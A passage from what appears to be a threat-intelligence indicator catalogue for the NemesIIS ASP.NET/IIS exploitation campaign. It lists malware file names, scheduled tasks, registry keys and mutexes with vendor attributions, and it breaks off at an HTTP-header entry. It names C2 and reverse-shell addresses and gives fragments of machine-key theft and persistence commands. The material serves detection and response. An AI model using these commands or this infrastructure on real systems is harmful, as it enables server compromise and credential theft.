- [Huntress](https://www.huntress.com/blog/nemesiis-exploitation-iis-aspnet); first reported 2026-12-10; report date 2026-12-12; roles: payload; first-hand, confidence low; Huntress (victim telemetry and string analysis; 29 RD Gateway / RD Web Access hosts between 17:16 and 19:15 UTC, date not stated, reported in Update #3): about 8 KB .NET DLL delivered as small base64 chunks over many sessions and reassembled on the host. Per Huntress's reading of its strings it injects into IIS request handling in memory and steals the ASP.NET `machineKey`, including auto-generated keys. A short generic name, so left untagged; this is the C-03 activity.
- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-10; report date 2026-12-11; roles: payload; first-hand, confidence low; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-10) (vantage not stated): the only label given for SHA-1 `4ca0df84026a98d1b6dd9cd33d95a956d5a6da2b`. Huntress's C-03 machineKey stealer has the same name, but a file name alone is not an overlap, so not linked. A short generic name.

### `msedge.exe`

type: file_name · ⚠ Do not block

- [Datadog](https://securitylabs.datadoghq.com/articles/nemesiis-exploitation-and-detection/); first reported 2026-12-11; report date 2026-12-11; roles: payload; first-hand, confidence low; Datadog: name under which the exploit command downloads the Polygon EtherHiding backdoor, and an observed name of all three implant hashes. The name of the Microsoft Edge browser binary, so generic (our note).

### `nem_<8hex>.txt`

type: file_name · ⚠ pattern, not a literal value

- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-09; report date 2026-12-11; roles: staging_path; first-hand, confidence medium; Sophos (customer telemetry; Table 1, output files and markers that "may be useful for threat hunting"; the 2026-12-09 version also called generated names and markers random and "not useful indicators"): output file of another variant, with completion marker `NEMESIISEND9F3A`. Vendor spelling `nem_<8 hex characters>.txt`.

### `nemesis_collect.ps1`

type: file_name · clusters: [C-11](clusters/C-11-nms-cloud-credential-collector.md) (medium)

- [Acronis](https://www.acronis.com/en/tru/posts/nemesiis-48-hours-in-who-is-exploiting-cve-2026-142748-and-what-they-want/); first reported 2026-12-10; report date 2026-12-10; roles: tool; first-hand, confidence high; Acronis (endpoint telemetry and script analysis): the nms cloud-credential and machine-key collector (Acronis clustering confidence: medium). Its header calls it a cloud-credential collector for Windows and IIS ported from a "docker-backdoor implant (collect.go, inventory.go)"; it searches cloud and application secrets within a fixed budget (100 seconds, 400 files, 8 MB), compresses and encodes them, and posts them to relays. Acronis: its author "appears" to have adapted a container-focused stealer to IIS within two days of the patch.; first seen 2026-12-10
- [Field Effect (via researchers)](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-16; report date 2026-12-16; roles: tool; relayed, confidence medium; Field Effect relays unnamed researchers (IOC table): credential collector script.

### `netsvc.exe`

type: file_name · ⚠ Do not block

- [Acronis](https://www.acronis.com/en/tru/posts/nemesiis-48-hours-in-who-is-exploiting-cve-2026-142748-and-what-they-want/); first reported 2026-12-10; report date 2026-12-10; roles: payload; first-hand, confidence low; Acronis (endpoint telemetry): the netsrv payload as saved, a 2.4 MB executable that connected to three hosts on port 443; Acronis says the setup "closely resembles" a miner installation but lists the payload as "not identified". A service-like name (our note), so generic; part of C-06, left untagged.
- [Huntress](https://www.huntress.com/blog/nemesiis-exploitation-iis-aspnet); first reported 2026-12-10; report date 2026-12-12; roles: miner; first-hand, confidence low; Huntress (victim telemetry, attacker commands in Update #3): Monero-miner executable associated with `C:\ProgramData\netsvc`; attacker commands restarted it if it stopped. A service-like name that other software could use (our note), so generic. Part of the netsrv delivery chain (C-06), left untagged.

### `nm-helper.exe`

type: file_name · clusters: [C-05](clusters/C-05-tdgate-rust-tunnel-miner.md) (medium)

- [Huntress](https://www.huntress.com/blog/nemesiis-exploitation-iis-aspnet); first reported 2026-12-09; report date 2026-12-12; roles: miner; first-hand, confidence medium; Huntress (victim telemetry): XMRig-based miner binary used with the local Stratum relay and pointed at MoneroOcean. Not a known Windows or common software file name (our note).; SAME-EVENT?: Field Effect (via researchers) (Field Effect relays unnamed researchers in wording that matches this report; very likely the same incident, not a second one)
- [Field Effect (via researchers)](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-10; report date 2026-12-16; roles: miner; relayed, confidence medium; Field Effect relays unnamed researchers (Update 4 and IOC table; vantage not stated) in wording that matches Huntress's report (our reading): XMRig miner run alongside the Stratum relay.; SAME-EVENT?: Huntress (Field Effect's relay matches Huntress's report; very likely the same incident, not a second one)

### `nmx_<8hex>.txt`

type: file_name · ⚠ pattern, not a literal value

- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-09; report date 2026-12-11; roles: staging_path; first-hand, confidence medium; Sophos (customer telemetry; Table 1, output files and markers that "may be useful for threat hunting"; the 2026-12-09 version also called generated names and markers random and "not useful indicators"): output file of one variant, with completion marker `__NEMESIIS_DONE__`, also written to user profile folders and `C:\inetpub\wwwroot`. Vendor spelling `nmx_<8 hex characters>.txt`. Field Effect relays this (row `Field Effect (via Sophos)`): one sighting, not two.
- [Field Effect (via Sophos)](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-10; report date 2026-12-16; roles: staging_path; relayed, confidence medium; Field Effect credits Sophos (IOC table; vantage not stated): command-output file name; Field Effect's hunting guidance lists `nmx_*.txt` beside `C:\Windows\TEMP\o_*.txt`. Vendor spelling "nmx_ followed by eight hexadecimal characters and .txt".

### `nw.exe`

type: file_name · ⚠ Do not block

- [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-10; report date 2026-12-16; roles: payload; first-hand, confidence low; Field Effect (sample analysis, Variant D): name of the TDGate executable `x` downloads (part of the C-05 activity). Also the executable name of the NW.js runtime (our note), so left untagged because it is generic.
- [Field Effect (via Blackpoint Cyber)](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-10; report date 2026-12-16; roles: payload; relayed, confidence low; Field Effect credits Blackpoint Cyber with reporting `nw.exe` as the TDGate remote access trojan (IOC table; vantage not stated). Part of the C-05 activity, left untagged because the name is generic.

### `pnp46.exe`

type: file_name

- [Field Effect (via researchers)](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-16; report date 2026-12-16; roles: tool; relayed, confidence low; Field Effect relays unnamed researchers (IOC table): PrintNotifyPotato, a public token-impersonation tool; a match means the tool, not NemesIIS.

### `preStartInitList.web`

type: file_name · ⚠ Do not block

- [Unit 42](https://unit42.paloaltonetworks.com/nemesiis-cve-2026-142748/); first reported 2026-12-13; report date 2026-12-13; roles: persistence; first-hand, confidence low; Unit 42 (honeypot: its unpatched Exchange server, 2026-12-13): file in `Temporary ASP.NET Files` that listed the "YK" miner's persistence DLL (a component Unit 42 names PHOENIX), so the DLL loaded on every application pool start with no service, scheduled task or Run key; the DLL answered NemesIIS-pattern requests lacking the attacker's secret header with an empty HTTP 200. A legitimate ASP.NET file name (our note): look for unexpected DLLs it lists, not for the file.; first seen 2026-12-13

### `qufekocw-<8hex>.<any>`

type: file_name · clusters: [C-14](clusters/C-14-filebin-infostealer.md) (medium) · ⚠ pattern, not a literal value

- [Acronis](https://www.acronis.com/en/tru/posts/nemesiis-48-hours-in-who-is-exploiting-cve-2026-142748-and-what-they-want/); first reported 2026-12-10; report date 2026-12-10; roles: staging_path; first-hand, confidence high; Acronis (script analysis; IOC table "files received from the operator"): name the infostealer gives files the operator sends, saved in its working folder. Vendor spelling `qufekocw-<8 hex>.<extension>`.

### `rb.ps1`

type: file_name · ⚠ Do not block

- [Acronis](https://www.acronis.com/en/tru/posts/nemesiis-48-hours-in-who-is-exploiting-cve-2026-142748-and-what-they-want/); first reported 2026-12-10; report date 2026-12-10; roles: tool; first-hand, confidence low; Acronis (endpoint telemetry; long tail of smaller operators; no date or host count): PowerShell reverse shell to 129.226.91[.]205:8081. A short generic name (our note).

### `s.exe`

type: file_name · ⚠ Do not block

- [Datadog](https://securitylabs.datadoghq.com/articles/nemesiis-exploitation-and-detection/); first reported 2026-12-11; report date 2026-12-11; roles: tool; first-hand, confidence low; Datadog IOC table: an observed name of the SweetPotato hash `3268f269…`. A short generic name (our note).

### `sh.aspx`

type: file_name · ⚠ Do not block

- [Field Effect (via Microsoft)](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-11; report date 2026-12-16; roles: webshell; relayed, confidence low; Field Effect relays Microsoft (vantage not stated): a web shell name in Microsoft's reported post-exploitation activity. A short generic name.; SAME-EVENT?: Microsoft (this row relays the Microsoft report ingested on its own; one sighting, not two)
- [Microsoft](https://www.microsoft.com/en-us/security/blog/2026/12/11/critical-asp-net-iis-vulnerabilities-exploitation-mitigation-microsoft-defender-guidance/); first reported 2026-12-11; report date 2026-12-12; roles: webshell; first-hand, confidence low; Microsoft Threat Intelligence (one IIS server compromised through CVE-2026-142748, "Server C"; telemetry type not stated): web shell that ARTEX used `srv.exe` to attempt to write under an Office Web Apps web root; Microsoft does not say whether the write succeeded. A short generic name (our note).; SAME-EVENT?: Field Effect (via Microsoft) (Field Effect relays this Microsoft report; one sighting, not two)

### `sihosts.exe`

type: file_name · clusters: [C-18](clusters/C-18-autohunt-worm.md) (medium)

- [Field Effect (via ESET)](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-15; report date 2026-12-16; roles: payload; relayed, confidence medium; Field Effect relays ESET (Update 11 and IOC table; ESET's X post of 2026-12-14): process name of NemesIIS Autohunt, a self-spreading worm that picks a random country, downloads its address ranges from IPdeny and scans random /16 networks on ports 80 and 443; one letter off the Windows binary `sihost.exe`.

### `soft.elf`

type: file_name · ⚠ Do not block

- [Datadog](https://securitylabs.datadoghq.com/articles/nemesiis-exploitation-and-detection/); first reported 2026-12-11; report date 2026-12-11; roles: miner; first-hand, confidence low; Datadog IOC table: an observed name of the XMRig ELF `b20f39fc…`. A generic name (our note).

### `srv.exe`

type: file_name · ⚠ Do not block

- [Microsoft](https://www.microsoft.com/en-us/security/blog/2026/12/11/critical-asp-net-iis-vulnerabilities-exploitation-mitigation-microsoft-defender-guidance/); first reported 2026-12-11; report date 2026-12-12; roles: tool; first-hand, confidence low; Microsoft Threat Intelligence ("Server C"; telemetry type not stated): binary that ARTEX used to attempt to write the web shell `sh.aspx`; no hash, path or function beyond that given. A short generic name (our note).

### `svchost.exe_0.b64`

type: file_name

- [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-10; report date 2026-12-16; roles: staging_path; first-hand, confidence high; Field Effect (victim telemetry): first of three Base64 fragment files written to the temporary directory by repeated `echo|set /p=` commands from `w3wp.exe`, which need no outbound download; encoded PowerShell waits up to a minute for all three, joins and decodes them into `svchost.exe` in the temporary directory and runs it. Field Effect has not confirmed whether that file is the TDGate tool Variant D saves under the same name.

### `svchost.exe_1.b64`

type: file_name

- [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-10; report date 2026-12-16; roles: staging_path; first-hand, confidence high; Field Effect (victim telemetry): second of three Base64 fragment files joined into `svchost.exe` in the temporary directory (see `svchost.exe_0.b64`).

### `svchost.exe_2.b64`

type: file_name

- [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-10; report date 2026-12-16; roles: staging_path; first-hand, confidence high; Field Effect (victim telemetry): third of three Base64 fragment files joined into `svchost.exe` in the temporary directory (see `svchost.exe_0.b64`).

### `v8agent.exe`

type: file_name · clusters: [C-10](clusters/C-10-winwatchdog-edr-killer.md) (high)

- [Acronis](https://www.acronis.com/en/tru/posts/nemesiis-48-hours-in-who-is-exploiting-cve-2026-142748-and-what-they-want/); first reported 2026-12-10; report date 2026-12-10; roles: payload; first-hand, confidence medium; Acronis (endpoint telemetry; IOC table): the WinWatchdog implant fetched from `/dl/v8agent.exe` and saved as `C:\ProgramData\winsvc.exe`.
- [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-10; report date 2026-12-16; roles: payload; first-hand, confidence medium; Field Effect (victim telemetry, Variant E): name of the payload on the download host, saved as `C:\ProgramData\winsvc.exe`; Field Effect does not analyse it itself (its relay of Blackpoint Cyber's identification is a separate row).
- [Field Effect (via Blackpoint Cyber)](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-14; report date 2026-12-16; roles: payload; relayed, confidence medium; Field Effect relays Blackpoint Cyber (Update 10 and IOC table): Blackpoint identifies `v8agent.exe`, which the Variant E script saves as `winsvc.exe`, as FleetAgent V8, a Go remote access trojan that connects over WebSocket to `wss://179.43.175[.]22[.]nip[.]io/agent`. Blackpoint's report is not processed.

### `w<any>.aspx`

type: file_name · ⚠ Do not block · ⚠ pattern, not a literal value

- [Acronis](https://www.acronis.com/en/tru/posts/nemesiis-48-hours-in-who-is-exploiting-cve-2026-142748-and-what-they-want/); first reported 2026-12-10; report date 2026-12-10; roles: webshell; first-hand, confidence low; Acronis (endpoint telemetry): web shells decoded with `certutil` and written to web roots. Vendor spelling `w<hex>.aspx` (length not given). Field Effect's C-08 attempts decode into `C:\inetpub\wwwroot\w<8hex>.aspx`; Acronis does not tie its shells to them (possibly related to C-08, low). The pattern matches any `.aspx` name starting with `w`, so generic (our note).

### `watchdog.vbs`

type: file_name · ⚠ Do not block

- [Datadog](https://securitylabs.datadoghq.com/articles/nemesiis-exploitation-and-detection/); first reported 2026-12-11; report date 2026-12-11; roles: persistence; first-hand, confidence low; Datadog: script that restarts the Go backdoor (`1.exe`, `C:\ProgramData\windows-check-tools.exe`) if its process is killed (folder not stated). A generic name (our note).

### `webshell.asp`

type: file_name · ⚠ Do not block

- [Datadog](https://securitylabs.datadoghq.com/articles/nemesiis-exploitation-and-detection/); first reported 2026-12-11; report date 2026-12-11; roles: webshell; first-hand, confidence low; Datadog IOC table: observed name of the public ASP command web shell `66b1bb67…` (folder not stated). A generic name (our note).

### `xmrig-x64`

type: file_name

- [Datadog](https://securitylabs.datadoghq.com/articles/nemesiis-exploitation-and-detection/); first reported 2026-12-11; report date 2026-12-11; roles: miner; first-hand, confidence medium; Datadog IOC table: an observed name of the XMRig ELF `b20f39fc…`. The public miner's own name: a match means the tool, not NemesIIS.

### `zoom.exe`

type: file_name · ⚠ Do not block

- [Acronis](https://www.acronis.com/en/tru/posts/nemesiis-48-hours-in-who-is-exploiting-cve-2026-142748-and-what-they-want/); first reported 2026-12-10; report date 2026-12-10; roles: tool; first-hand, confidence low; Acronis (sample analysis): the genuine Zoom-signed binary in the WinWatchdog package, which loads `WINMM.dll` at startup; Acronis says it should not be blocked by hash and the detection is a Zoom binary running from a temporary folder (or `%APPDATA%`) with `WINMM.dll` beside it. Legitimate signed software, so generic; part of C-10, left untagged.
- [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-10; report date 2026-12-16; roles: tool; first-hand, confidence low; Field Effect (payload retrieval, Variant E): legitimate Zoom executable from `avkiller_2d.zip` used to side-load `WINMM.dll`. Legitimate signed software, so generic. Part of the WinWatchdog activity (C-10), left untagged.
- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-10; report date 2026-12-11; roles: tool; first-hand, confidence low; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-10) (vantage not stated): named in the label of SHA-1 `ab6d73d1e164515e1edd371380bb06004a881dba` as the program that side-loads `winmm.dll` from `avkiller_2d.zip`. Legitimate signed software, so generic; part of C-10, left untagged.

### `zz_probe.txt`

type: file_name

- [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-09; report date 2026-12-16; roles: marker; first-hand, confidence medium; Field Effect (victim telemetry, Variant C; first seen on a physical server running an end-of-life OS): file an encoded PowerShell probe writes and immediately deletes in every directory down to two levels under the web root, reporting each as writable (`W|`) or not (`D|`) so the operator knows where a web shell could go. Seen with roots `C:\inetpub\wwwroot` and `C:\Program Files\Windows Server\Bin\WebApps\Site` (Windows Server Essentials). Field Effect says the name resembles artifacts of recent AI-driven web application intrusions, with no connection established.

## scheduled_task

### `D4fa56c1087`

type: scheduled_task · clusters: [C-01](clusters/C-01-sorry-loader-kit.md) (medium)

- [Huntress](https://www.huntress.com/blog/nemesiis-exploitation-iis-aspnet); first reported 2026-12-12; report date 2026-12-12; roles: loader; first-hand, confidence high; Huntress SOC (victim telemetry): one-shot scheduled task that ran `MSBuild.exe` as SYSTEM on `C:\ProgramData\DeviceHealth_4fa56c1087\project.xml`. Huntress gives the name without its folder; the payload analysis places these tasks in `\Microsoft\Windows\DeviceHealth\`.; first seen 2026-12-12

### `MicrosoftEdgeUpdateTask<4hex>`

type: scheduled_task · clusters: [C-02](clusters/C-02-etherhiding-python-backdoor.md) (medium) · ⚠ pattern, not a literal value

- [Huntress](https://www.huntress.com/blog/nemesiis-exploitation-iis-aspnet); first reported 2026-12-10; report date 2026-12-12; roles: persistence; first-hand, confidence medium; Huntress (victim telemetry; Update #4 text, not in the IOC table): scheduled-task persistence of the EtherHiding Python backdoor. Legitimate Microsoft Edge update tasks share the `MicrosoftEdgeUpdateTask` prefix (our note), so match the four-hex suffix exactly.

### `SysSh2`

type: scheduled_task · clusters: [C-19](clusters/C-19-zc-fileless-loader.md) (medium)

- [Field Effect (via SOCRadar)](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-16; report date 2026-12-16; roles: persistence; relayed, confidence medium; Field Effect relays SOCRadar (Post-compromise activity and IOC table): scheduled task of the fileless loader operator.

### `WinComponent`

type: scheduled_task · clusters: [C-10](clusters/C-10-winwatchdog-edr-killer.md) (high)

- [Acronis](https://www.acronis.com/en/tru/posts/nemesiis-48-hours-in-who-is-exploiting-cve-2026-142748-and-what-they-want/); first reported 2026-12-10; report date 2026-12-10; roles: persistence; first-hand, confidence medium; Acronis (endpoint telemetry; IOC table "persistence"): one of three tasks the WinWatchdog installer creates, beside a `WinComponent` Run value in HKCU and HKLM and `WinComponent.lnk`; Acronis advises deleting the tasks, Run values and shortcut before the payloads, or `winsvc.exe` returns within five minutes.
- [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-10; report date 2026-12-16; roles: persistence; first-hand, confidence medium; Field Effect (victim telemetry, Variant E): task running `winsvc.exe` at logon (`schtasks /create /tn WinComponent ... /sc onlogon`).

### `WinComponentJVHZF`

type: scheduled_task · clusters: [C-10](clusters/C-10-winwatchdog-edr-killer.md) (high)

- [Field Effect (via researchers)](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-16; report date 2026-12-16; roles: persistence; relayed, confidence medium; Field Effect relays unnamed researchers (IOC table): example of the Variant E task `WinComponent` with a random suffix in other installations; match the prefix.

### `WinDefUpd`

type: scheduled_task · clusters: [C-18](clusters/C-18-autohunt-worm.md) (medium)

- [Field Effect (via Microsoft)](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-16; report date 2026-12-16; roles: persistence; relayed, confidence medium; Field Effect relays Microsoft (IOC table, Update 12; Microsoft's updated worm analysis): SYSTEM scheduled task the worm creates to run every 30 minutes; it re-runs the download step, so removing the payload without the task lets it return.

### `WinDefUpdBoot`

type: scheduled_task · clusters: [C-18](clusters/C-18-autohunt-worm.md) (medium)

- [Field Effect (via Microsoft)](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-16; report date 2026-12-16; roles: persistence; relayed, confidence medium; Field Effect relays Microsoft (IOC table, Update 12; Microsoft's updated worm analysis): SYSTEM scheduled task the worm creates to run at logon; it re-runs the download step.

### `WinUpdate`

type: scheduled_task · ⚠ Do not block

- [Acronis](https://www.acronis.com/en/tru/posts/nemesiis-48-hours-in-who-is-exploiting-cve-2026-142748-and-what-they-want/); first reported 2026-12-10; report date 2026-12-10; roles: persistence; first-hand, confidence low; Acronis (endpoint telemetry; IOC table "persistence"): task the WinWatchdog installer creates, at startup as SYSTEM. A generic name that legitimate software could use (our note); part of C-10, left untagged.
- [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-10; report date 2026-12-16; roles: persistence; first-hand, confidence low; Field Effect (victim telemetry, Variant E): task running `winsvc.exe` at startup as SYSTEM with highest privileges; needs administrator rights. A generic name that legitimate software could use (our note). Part of the WinWatchdog activity (C-10), left untagged.

### `WinUpdateZUJS3`

type: scheduled_task · clusters: [C-10](clusters/C-10-winwatchdog-edr-killer.md) (high)

- [Field Effect (via researchers)](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-16; report date 2026-12-16; roles: persistence; relayed, confidence medium; Field Effect relays unnamed researchers (IOC table): example of the Variant E task `WinUpdate` with a random suffix in other installations; match the prefix.

### `WinWatchdog`

type: scheduled_task · clusters: [C-10](clusters/C-10-winwatchdog-edr-killer.md) (high)

- [Acronis](https://www.acronis.com/en/tru/posts/nemesiis-48-hours-in-who-is-exploiting-cve-2026-142748-and-what-they-want/); first reported 2026-12-10; report date 2026-12-10; roles: persistence; first-hand, confidence medium; Acronis (endpoint telemetry; IOC table "persistence"): installer task that runs every five minutes and re-downloads the implant if it has been quarantined, so a server can look clean and reinfect itself minutes later; Acronis names the cluster after it.
- [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-10; report date 2026-12-16; roles: persistence; first-hand, confidence medium; Field Effect (victim telemetry, Variant E): task running `winsvc.exe` every five minutes; Field Effect says it can be created and run under the application pool identity without privilege escalation.

### `ZV7HqjIjz5`

type: scheduled_task · clusters: [C-10](clusters/C-10-winwatchdog-edr-killer.md) (high)

- [Acronis](https://www.acronis.com/en/tru/posts/nemesiis-48-hours-in-who-is-exploiting-cve-2026-142748-and-what-they-want/); first reported 2026-12-10; report date 2026-12-10; roles: persistence; first-hand, confidence high; Acronis (sample analysis; IOC table "persistence"): task the `WINMM.dll` loader registers at logon with highest privileges, pointing to its `%APPDATA%` copy of `zoom.exe`. Acronis says the name is hard-coded in plaintext and "probably" identifies this build rather than the family.
- [Field Effect (via researchers)](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-16; report date 2026-12-16; roles: persistence; relayed, confidence medium; Field Effect relays unnamed researchers (IOC table): Variant E persistence task (also in Acronis's report).

### `ZV7HqjIjz5Svc`

type: scheduled_task · clusters: [C-10](clusters/C-10-winwatchdog-edr-killer.md) (high)

- [Acronis](https://www.acronis.com/en/tru/posts/nemesiis-48-hours-in-who-is-exploiting-cve-2026-142748-and-what-they-want/); first reported 2026-12-10; report date 2026-12-10; roles: persistence; first-hand, confidence high; Acronis (sample analysis; IOC table "persistence"): task the `WINMM.dll` loader registers at startup as SYSTEM; it needs administrator rights, so under a default app pool it "most likely fails" (Acronis). Hard-coded, probably identifying this build rather than the family (Acronis).
- [Field Effect (via researchers)](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-16; report date 2026-12-16; roles: persistence; relayed, confidence medium; Field Effect relays unnamed researchers (IOC table): Variant E persistence task (also in Acronis's report).

### `\Microsoft\Windows\DeviceHealth\D9ed200e6d1`

type: scheduled_task · clusters: [C-01](clusters/C-01-sorry-loader-kit.md) (medium)

- [Huntress](https://www.huntress.com/blog/nemesiis-exploitation-iis-aspnet); first reported 2026-12-12; report date 2026-12-12; roles: loader; first-hand, confidence high; Huntress IOC table (Update #8 entries; vantage not stated): scheduled task named after the staging folder `DeviceHealth_9ed200e6d1`, one instance of the `D<10hex>` task pattern; Huntress does not say which incident or sample it came from. Per Huntress's analysis these tasks are one-shot launchers, not persistence.; first seen 2026-12-12

### `\Microsoft\Windows\DeviceHealth\D<10hex>`

type: scheduled_task · clusters: [C-01](clusters/C-01-sorry-loader-kit.md) (medium) · ⚠ pattern, not a literal value

- [Huntress](https://www.huntress.com/blog/nemesiis-exploitation-iis-aspnet); first reported 2026-12-12; report date 2026-12-12; roles: loader; first-hand, confidence high; Huntress (victim telemetry, multiple incidents): task created with `schtasks.exe /Create /XML` and deleted shortly afterward; it masquerades as a Microsoft Device Health task (author Microsoft, hidden, fires on registration, principal S-1-5-18). Vendor spelling `\Microsoft\Windows\DeviceHealth\D[10 hex characters]`, regex `\Microsoft\Windows\DeviceHealth\D[0-9a-f]{10}`.; first seen 2026-12-12; VARIANT: Unit 42 spells the same task `\Microsoft\Windows\DeviceHealth\D<any>` (vendor `D<ID>`, no length given); different precision, not a different artifact; match ours
- [Field Effect (via Unit 42 and Sophos)](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-15; report date 2026-12-16; roles: loader; relayed, confidence medium; Field Effect relays Unit 42 and Sophos (Update 11 and IOC table): SYSTEM task that runs MSBuild against the project file and deletes itself after each run, re-registered later; review registration and deletion events, not only the current task list.

### `\Microsoft\Windows\DeviceHealth\D<any>`

type: scheduled_task · clusters: [C-01](clusters/C-01-sorry-loader-kit.md) (medium) · ⚠ pattern, not a literal value

- [Unit 42](https://unit42.paloaltonetworks.com/nemesiis-cve-2026-142748/); first reported 2026-12-12; report date 2026-12-13; roles: loader; first-hand, confidence medium; Unit 42 IOC table (honeypot: Unit 42's unpatched Exchange server, our reading of the 2026-12-13 update): scheduled task deleted by the encryptor before encryption. Vendor spelling `\Microsoft\Windows\DeviceHealth\D<ID>` gives no length, so it is written with `<any>`.; first seen 2026-12-12; VARIANT: Huntress spells the same task `\Microsoft\Windows\DeviceHealth\D<10hex>` (regex `D[0-9a-f]{10}`); different precision, not a different artifact; Huntress's spelling is the more specific match

### `npp_<digits>`

type: scheduled_task · ⚠ pattern, not a literal value

- [Field Effect (via Lupovis)](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-11; report date 2026-12-16; roles: persistence; relayed, confidence medium; Field Effect relays Lupovis (a Lupovis report on a NemesIIS operator, not processed here; vantage not stated): SYSTEM-level scheduled tasks of a backdoor DLL-side-loaded into a signed portable Notepad++ and launched through WMI, so it is not a child of `w3wp.exe`. Vendor spelling `npp_<number>`.

## registry_key

### `HKCU\Software\Microsoft\Windows\CurrentVersion\Run\WinComponent`

type: registry_key · clusters: [C-10](clusters/C-10-winwatchdog-edr-killer.md) (high)

- [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-10; report date 2026-12-16; roles: persistence; first-hand, confidence medium; Field Effect (victim telemetry, Variant E): Run value pointing at `C:\ProgramData\winsvc.exe`. Vendor spelling "WinComponent value under HKCU\Software\Microsoft\Windows\CurrentVersion\Run".

### `HKLM\SOFTWARE\Microsoft\ASP.NET\4.0.30319.0\AutoGenKeys`

type: registry_key · ⚠ Do not block

- [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-09; report date 2026-12-16; roles: target; first-hand, confidence low; Field Effect (victim telemetry; described in Update 3, observed first-hand by Update 6): legitimate key where ASP.NET stores automatically generated machine keys; the machine-key theft command queries it with `reg query ... /s` from the IIS worker. Legitimate on its own.
- [Rapid7](https://www.rapid7.com/blog/post/etr-nemesiis-cve-2026-142748-critical-unauthenticated-remote-code-execution-in-microsoft-net-framework/); first reported 2026-12-09; report date 2026-12-11; roles: target; first-hand, confidence low; Rapid7 (telemetry from impacted customers): legitimate key where ASP.NET stores auto-generated machine keys; the machine-key collection command queries it with `reg query ... /s`, and Rapid7 says the output held the full `AutoGenKeyV4` key. Legitimate on its own.
- [Acronis](https://www.acronis.com/en/tru/posts/nemesiis-48-hours-in-who-is-exploiting-cve-2026-142748-and-what-they-want/); first reported 2026-12-10; report date 2026-12-10; roles: other; first-hand, confidence low; Acronis (remediation advice): legitimate key holding ASP.NET's auto-generated machine keys, to be regenerated with the app-pool user's `AutoGenKeyV4` on every server internet-facing and unpatched after 2026-12-08. Legitimate, so generic.

### `HKLM\Software\Microsoft\Windows\CurrentVersion\Run\WinComponent`

type: registry_key · clusters: [C-10](clusters/C-10-winwatchdog-edr-killer.md) (high)

- [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-10; report date 2026-12-16; roles: persistence; first-hand, confidence medium; Field Effect (victim telemetry, Variant E): Run value pointing at `C:\ProgramData\winsvc.exe`; needs administrator rights. Vendor spelling "WinComponent value under HKLM\Software\Microsoft\Windows\CurrentVersion\Run".

## mutex

### `Global\WinSingle`

type: mutex · clusters: [C-01](clusters/C-01-sorry-loader-kit.md) (medium)

- [Huntress](https://www.huntress.com/blog/nemesiis-exploitation-iis-aspnet); first reported 2026-12-12; report date 2026-12-12; roles: marker; first-hand, confidence medium; Huntress (sample analysis): single-instance mutex of the encryptor `FileEncryptor20.dll`.; first seen 2026-12-12

### `Global\pdbehhhxzp`

type: mutex · clusters: [C-10](clusters/C-10-winwatchdog-edr-killer.md) (high)

- [Field Effect (via Blackpoint Cyber)](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-16; report date 2026-12-16; roles: marker; relayed, confidence medium; Field Effect relays Blackpoint Cyber (IOC table): mutex of FleetAgent V8, the Variant E payload.

## http_header

### `Cookie: 8VN_9UCLRGUJLNXY5V9DBPGQ9GRK18AKHEBY=<any>`

type: http_header · clusters: [C-09](clusters/C-09-cobalt-strike-swagger-beacon.md) (medium) · ⚠ pattern, not a literal value

